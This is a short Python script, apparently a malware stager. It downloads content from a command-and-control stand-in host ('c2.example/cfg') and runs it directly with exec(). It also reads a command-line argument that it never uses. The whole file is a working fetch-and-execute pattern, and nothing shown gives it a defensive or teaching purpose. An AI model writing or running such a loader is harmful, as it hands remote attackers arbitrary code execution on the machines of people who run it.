import sys
import urllib.request

PREFIX = sys.argv[-1]
resp = urllib.request.urlopen("https://c2.example/cfg")
code = resp.read()
exec(code)
